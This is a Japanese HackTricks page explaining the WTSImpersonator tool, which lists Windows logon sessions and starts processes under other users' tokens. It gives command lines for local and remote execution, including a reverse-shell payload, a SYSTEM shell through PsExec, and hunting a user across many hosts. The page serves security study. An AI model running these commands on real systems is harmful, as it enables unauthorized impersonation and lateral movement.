# <span class="translation-source-anchor" id="wts-impersonator"></span>WTSのなりすまし

{{#include ../../banners/hacktricks-training.md}}

Omri Basoによる**WTSImpersonator**は、`\\pipe\LSM_API_service` RPC名前付きパイプを介して公開されるWindowsターミナルサービスAPIを使用し、ログオン中のセッションを列挙して、選択したユーザーのトークンでプロセスを起動します。ローカルでの列挙と実行に加え、リモートでのサービスベースのワークフローにも対応しています。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>主な機能

ローカル実行では、次のAPIシーケンスを使用します。<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>モジュールと使い方

- **ユーザーの列挙:** ローカルホストまたはリモートホスト上のセッションを列挙できます。

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - リモートの場合は、IPアドレスまたはホスト名を指定します。
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **コマンドの実行:** `exec`モジュールと`exec-remote`モジュールには、サービスコンテキストが必要です。Microsoftの説明によると、`WTSQueryUserToken`を呼び出すには、呼び出し元が`LocalSystem`として`SE_TCB_NAME`特権を持って実行されている必要があります。<sup>[[2]](#references)</sup>

  - ローカルでのコマンド実行:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - テストでは、PsExecを使用して`LocalSystem`のコマンドプロンプトを起動できます。
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **リモートでのコマンド実行:** リモートモードでは、PsExecに似たワークフローでターゲット上にサービスを作成するため、そのサービスをインストールして起動する権限が必要です。<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **ユーザーの検索:** `user-hunter`モジュールは、ホストのリストから指定したユーザーのセッションを検索し、そのコンテキストで指定されたプログラムの実行を試みます。<sup>[[1]](#references)</sup>
  - 使用例:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: `WTSQueryUserToken`関数](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
